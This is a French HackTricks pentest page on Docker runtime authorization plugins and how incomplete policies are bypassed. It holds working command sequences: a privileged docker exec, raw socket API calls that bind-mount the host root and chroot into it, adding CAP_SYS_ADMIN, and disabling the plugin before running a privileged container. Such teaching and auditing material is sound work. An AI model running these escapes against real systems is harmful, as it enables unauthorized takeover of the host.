# <span class="translation-source-anchor" id="runtime-authorization-plugins"></span>Plugins d’autorisation à l’exécution

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Présentation

Les plugins d’autorisation à l’exécution constituent une couche de stratégie supplémentaire qui détermine si un appelant peut effectuer une action donnée sur le démon. Docker en est l’exemple classique. Par défaut, toute personne pouvant communiquer avec le démon Docker dispose effectivement d’un contrôle étendu sur celui-ci. Les plugins d’autorisation tentent de restreindre ce modèle en examinant l’utilisateur authentifié et l’opération d’API demandée, puis en autorisant ou en refusant la requête selon la stratégie.

Ce sujet mérite une page à part, car il modifie le modèle d’exploitation lorsqu’un attaquant a déjà accès à une API Docker ou à un utilisateur du groupe `docker`. Dans de tels environnements, la question n’est plus seulement « puis-je joindre le démon ? », mais aussi « le démon est-il protégé par une couche d’autorisation et, dans l’affirmative, cette couche peut-elle être contournée via des points de terminaison non gérés, une analyse JSON fragile ou des permissions de gestion des plugins ? »

## <span class="translation-source-anchor" id="operation"></span>Fonctionnement

Lorsqu’une requête atteint le démon Docker, le sous-système d’autorisation peut transmettre le contexte de la requête à un ou plusieurs plugins installés. Le plugin voit l’identité de l’utilisateur authentifié, les détails de la requête, certains en-têtes et des parties du corps de la requête ou de la réponse lorsque le type de contenu s’y prête. Plusieurs plugins peuvent être enchaînés, et l’accès n’est accordé que si tous autorisent la requête.

Ce modèle semble robuste, mais sa sûreté dépend entièrement de la compréhension qu’a l’auteur de la stratégie de l’ensemble de l’API. Un plugin qui bloque `docker run --privileged` mais ignore `docker exec`, ne tient pas compte de clés JSON alternatives telles que `Binds` au niveau supérieur, ou autorise l’administration des plugins, peut donner une fausse impression de restriction tout en laissant ouvertes des voies directes d’élévation de privilèges.

## <span class="translation-source-anchor" id="common-plugin-targets"></span>Cibles courantes des plugins

Les principaux éléments à examiner lors de l’audit de la stratégie sont :

- les points de terminaison de création de conteneurs
- les champs `HostConfig`, tels que `Binds`, `Mounts`, `Privileged`, `CapAdd`, `PidMode` et les options de partage d’espaces de noms
- le comportement de `docker exec`
- les points de terminaison de gestion des plugins
- tout point de terminaison susceptible de déclencher indirectement des actions à l’exécution qui sortent du modèle de stratégie prévu

Historiquement, des exemples comme le plugin `authz` de Twistlock et des plugins pédagogiques simples comme `authobot` ont facilité l’étude de ce modèle, car leurs fichiers de stratégie et leurs chemins de code montraient comment était réellement implémentée la correspondance entre les points de terminaison et les actions. Pour les travaux d’évaluation, la leçon essentielle est que l’auteur de la stratégie doit comprendre toute la surface de l’API, et pas seulement les commandes CLI les plus visibles.

## <span class="translation-source-anchor" id="abuse"></span>Exploitation

Le premier objectif est de déterminer ce qui est réellement bloqué. Si le démon refuse une action, le message d’erreur révèle souvent le nom du plugin, ce qui aide à identifier le mécanisme de contrôle utilisé :

```bash
docker ps
docker run --rm -it --privileged ubuntu:24.04 bash
docker plugin ls
```

Si vous avez besoin d’un profilage plus approfondi des points de terminaison, des outils comme `docker_auth_profiler` sont utiles, car ils automatisent la tâche autrement répétitive consistant à vérifier quelles routes d’API et quelles structures JSON sont réellement autorisées par le plug-in.

Si l’environnement utilise un plug-in personnalisé et que vous pouvez interagir avec l’API, énumérez les champs d’objet réellement filtrés :

```bash
docker version
docker inspect <container> 2>/dev/null | head
curl --unix-socket /var/run/docker.sock http:/version
curl --unix-socket /var/run/docker.sock http:/v1.41/containers/json
```

Ces vérifications sont importantes, car de nombreux échecs d’autorisation concernent des champs précis plutôt qu’un concept dans son ensemble. Un plug-in peut rejeter un motif de CLI sans bloquer complètement la structure d’API équivalente.

### <span class="translation-source-anchor" id="full-example-docker-exec-adds-privilege-after-container-creation"></span>Exemple complet : `docker exec` ajoute des privilèges après la création du conteneur

Une politique qui bloque la création de conteneurs privilégiés, mais autorise la création de conteneurs sans confinement ainsi que `docker exec`, peut tout de même être contournée :

```bash
docker run -d --security-opt seccomp=unconfined --security-opt apparmor=unconfined ubuntu:24.04 sleep infinity
docker ps
docker exec -it --privileged <container_id> bash
```

Si le démon accepte la deuxième étape, l’utilisateur a rétabli un processus interactif privilégié à l’intérieur d’un conteneur que l’auteur de la politique pensait confiné.

Une règle `sudo` restreinte peut ouvrir la même voie, même si l’appelant ne peut pas accéder directement au socket Docker. Par exemple, une autorisation portant sur `/usr/bin/docker exec *` et exécutée en tant que root peut permettre à l’appelant de fournir les options Docker `--privileged` et `--user root`. Un conteneur en cours d’exécution reste nécessaire ; sur certains hôtes Linux, son ID est visible dans la ligne de commande d’un processus `containerd-shim` lorsque `docker ps` est interdit. Considérez la règle comme une piste à examiner : vérifiez la politique sudo effective, les contrôles d’autorisation du démon, les espaces de noms utilisateur, ainsi que la capacité du processus obtenu à accéder à un périphérique hôte ou à un montage hôte accessible en écriture. Docker documente les options exec dans sa [référence CLI](https://docs.docker.com/reference/cli/docker/container/exec/).

Un wrapper exécuté en tant que root qui accepte un fichier Compose choisi par l’appelant doit valider l’intégralité du [modèle de service Compose](https://docs.docker.com/reference/compose-file/services/), et pas seulement rejeter `privileged: true` et exiger `:ro` pour les montages bind. Vérifiez `cap_add`, `security_opt`, les périphériques, les espaces de noms, les entrées de build et toutes les syntaxes de volume prises en charge. Un montage bind en lecture seule peut malgré tout devenir accessible en écriture depuis un conteneur doté de capacités adéquates et d’un confinement de sécurité assoupli, selon la politique du démon et du noyau. Les listes d’autorisation des chemins hôtes fondées uniquement sur un préfixe et les vérifications des liens symboliques sur le dernier composant du chemin doivent également être examinées. Une règle sudo et un appel littéral à `docker-compose up` permettent d’identifier une piste ; l’exploitabilité dépend de la validation effective du wrapper et des restrictions d’exécution du démon.

### <span class="translation-source-anchor" id="full-example-bind-mount-through-raw-api"></span>Exemple complet : montage bind via l’API brute

Certaines politiques défectueuses n’inspectent qu’une seule forme JSON. Si le montage bind du système de fichiers racine n’est pas bloqué de façon cohérente, l’hôte peut tout de même être monté :

```bash
docker version
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","Binds":["/:/host"]}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> chroot /host /bin/bash
```

La même idée peut également apparaître sous `HostConfig` :

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"Binds":["/:/host"]}}' \
  http:/v1.41/containers/create
```

L’impact est une évasion complète du système de fichiers hôte. Le point intéressant est que le contournement est dû à une couverture incomplète de la politique, et non à un bogue du noyau.

### <span class="translation-source-anchor" id="full-example-unchecked-capability-attribute"></span>Exemple complet : attribut de capacité non vérifié

Si la politique oublie de filtrer un attribut lié aux capacités, l’attaquant peut créer un conteneur qui récupère une capacité dangereuse :

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"CapAdd":["SYS_ADMIN"]}}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> bash
capsh --print
```

Dès que `CAP_SYS_ADMIN` ou une capacité d’une puissance similaire est présente, de nombreuses techniques de sortie de conteneur décrites dans [capabilities.md](protections/capabilities.md) et [privileged-containers.md](privileged-containers.md) deviennent possibles.

### <span class="translation-source-anchor" id="full-example-disabling-the-plugin"></span>Exemple complet : désactivation du plug-in

Si les opérations de gestion des extensions sont autorisées, le contournement le plus simple consiste peut-être à désactiver complètement le contrôle :

```bash
docker plugin ls
docker plugin disable <plugin_name>
docker run --rm -it --privileged -v /:/host ubuntu:24.04 chroot /host /bin/bash
docker plugin enable <plugin_name>
```

Il s’agit d’une défaillance de la politique au niveau du plan de contrôle. La couche d’autorisation existe, mais l’utilisateur qu’elle était censée restreindre conserve le droit de la désactiver.

## <span class="translation-source-anchor" id="checks"></span>Vérifications

Ces commandes visent à déterminer s’il existe une couche de politique et si elle semble complète ou superficielle.

```bash
docker plugin ls
docker info 2>/dev/null | grep -i authorization
docker run --rm -it --privileged ubuntu:24.04 bash
curl --unix-socket /var/run/docker.sock http:/v1.41/plugins 2>/dev/null
```

Voici les éléments intéressants :

- Les messages de refus qui mentionnent le nom d’une extension confirment l’existence d’une couche d’autorisation et révèlent souvent l’implémentation exacte.
- Une liste d’extensions visible par l’attaquant peut suffire à déterminer s’il est possible de les désactiver ou de les reconfigurer.
- Toute politique qui bloque uniquement les actions CLI évidentes, mais pas les requêtes API directes, doit être considérée comme contournable tant que le contraire n’a pas été démontré.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valeurs par défaut des runtimes

| Runtime / plateforme | État par défaut | Comportement par défaut | Affaiblissement manuel courant |
| --- | --- | --- | --- |
| Moteur Docker | Désactivé par défaut | L’accès au démon est, en pratique, tout ou rien, sauf si un plug-in d’autorisation est configuré | Politique de plug-in incomplète, listes de blocage au lieu de listes d’autorisation, gestion des plug-ins autorisée, lacunes au niveau des champs |
| Podman | Pas d’équivalent direct courant | Podman s’appuie généralement davantage sur les permissions Unix, l’exécution sans privilèges et les choix d’exposition de l’API que sur les plug-ins d’autorisation de Docker | Exposition large d’une API Podman exécutée avec les privilèges root, permissions faibles du socket |
| containerd / CRI-O | Modèle de contrôle différent | Ces moteurs s’appuient généralement sur les permissions des sockets, les limites de confiance des nœuds et les contrôles de l’orchestrateur de niveau supérieur, plutôt que sur les plug-ins d’autorisation de Docker | montage du socket dans les charges de travail, hypothèses de confiance locales au nœud insuffisantes |
| Kubernetes | Utilise l’authentification et l’autorisation au niveau du serveur d’API et du kubelet, et non les plugins d’autorisation de Docker | Le RBAC du cluster et les contrôles d’admission constituent la principale couche de stratégie | RBAC trop permissif, stratégie d’admission insuffisante, exposition directe des API du kubelet ou du moteur d’exécution |

{{#include ../../../banners/hacktricks-training.md}}
